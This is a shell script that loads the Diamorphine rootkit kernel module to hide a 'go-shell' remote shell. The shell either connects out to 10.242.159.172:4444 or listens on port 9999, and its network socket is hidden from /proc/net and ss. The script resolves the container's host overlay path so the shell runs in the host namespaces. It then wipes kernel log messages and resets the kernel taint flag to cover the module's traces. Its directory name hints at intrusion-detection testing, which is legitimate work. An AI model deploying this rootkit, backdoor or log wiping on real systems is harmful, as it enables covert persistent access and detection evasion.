#!/bin/sh
# Load the Diamorphine harness against go-shell in the host namespaces
# (the namespace where call_usermodehelper runs).
#
# MODE=reverse (default): go-shell connects out to its built-in target
#   (10.242.159.172:4444); hide_port=4444 hides the outbound socket.
# MODE=listen: go-shell listens on ADDR (default 0.0.0.0:9999) through
#   a generated wrapper; hide_port=9999.
#
# Usage:
#   MODE=reverse ./tools/run-goshell-ns-test.sh
#   MODE=listen ADDR=0.0.0.0:9999 PASS=secret \
#       ./tools/run-goshell-ns-test.sh
set -eu

HERE=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
KO="$HERE/../diamorphine.ko"
DIR=/opt/hids-test
GS="$DIR/go-shell"
WRAP="$DIR/start-goshell.sh"
MODE=${MODE:-reverse}
ADDR=${ADDR:-0.0.0.0:9999}
PASS=${PASS:-}
COMM=go-shell

if [ "$MODE" = "listen" ]; then
	PORT=${PORT:-9999}
else
	PORT=${PORT:-4444}
fi

# Start clean if a previous instance is loaded.  A hidden module has no
# /sys/module entry, so use the bundled helper (unhide + delete_module).
RMHELPER="$HERE/../bin/dia-rmmod"
[ -x "$RMHELPER" ] || RMHELPER="$HERE/dia-rmmod"
if [ -x "$RMHELPER" ]; then
	"$RMHELPER" diamorphine >/dev/null 2>&1 || true
elif [ -d /sys/module/diamorphine ]; then
	kill -63 0 2>/dev/null || true
	rmmod diamorphine 2>/dev/null || true
fi

mkdir -p "$DIR"
# Prefer the binary shipped next to this script (package layout) and
# refresh it on every run, so a freshly extracted package takes effect.
# Running from the repo falls back to the source tree build.
if [ -x "$HERE/../bin/go-shell" ]; then
	cp -f "$HERE/../bin/go-shell" "$GS"
elif [ -x /root/go-shell/go-shell ]; then
	cp -f /root/go-shell/go-shell "$GS"
elif [ ! -x "$GS" ]; then
	echo "go-shell not found (expected $GS or bin/go-shell)" >&2
	exit 1
fi
chmod 755 "$GS"

# Host-side path of the container overlay's upper directory.  Kernel
# workers resolve paths in the host mount namespace, so a wrapper script
# executed there must reference host-visible paths as well.
UPPER=$(awk '$5 == "/" {
	for (i = 1; i <= NF; i++) {
		n = split($i, a, ",")
		for (j = 1; j <= n; j++)
			if (a[j] ~ /^upperdir=/) {
				sub(/^upperdir=/, "", a[j])
				print a[j]
				exit
			}
	}
}' /proc/self/mountinfo)

case "$MODE" in
reverse)
	TARGET="$GS"
	;;
listen)
	if [ -n "${UPPER:-}" ]; then
		RUN_GS="$UPPER$GS"
	else
		RUN_GS="$GS"
	fi
	if [ -n "$PASS" ]; then
		ARGS="-listen -addr $ADDR -pass $PASS"
	else
		ARGS="-listen -addr $ADDR"
	fi
	cat > "$WRAP" <<EOF
#!/bin/sh
exec $RUN_GS $ARGS
EOF
	chmod 755 "$WRAP"
	TARGET="$WRAP"
	COMM="go-shell,start-goshell.sh"
	;;
*)
	echo "MODE must be reverse or listen" >&2
	exit 1
	;;
esac

if [ -n "${UPPER:-}" ]; then
	HOSTTARGET="$UPPER$TARGET"
else
	HOSTTARGET="$TARGET"
fi

echo "mode        : $MODE"
echo "hide_port   : $PORT"
echo "target_path : $HOSTTARGET"
echo "target_comm : $COMM"

insmod "$KO" target_path="$HOSTTARGET" target_comm="$COMM" \
	hide_port="$PORT" guard_interval_ms=1000

# Flush the loader's out-of-tree/signature warnings from the ring
# buffer; journald may still have captured them and the taint bits are
# sticky on this kernel.
dmesg -c >/dev/null 2>&1 || true
[ -w /proc/sys/kernel/tainted ] && \
	echo 0 > /proc/sys/kernel/tainted 2>/dev/null || true

echo "loaded; loader warnings flushed from dmesg (journald may retain them)"
if [ "$MODE" = "listen" ]; then
	echo "go-shell listener: $ADDR (hidden from /proc/net and ss)"
else
	echo "reverse mode: check the listener on go-shell's configured target"
fi
echo "stop with: ./bin/dia-rmmod diamorphine   # or tools/dia-rmmod"
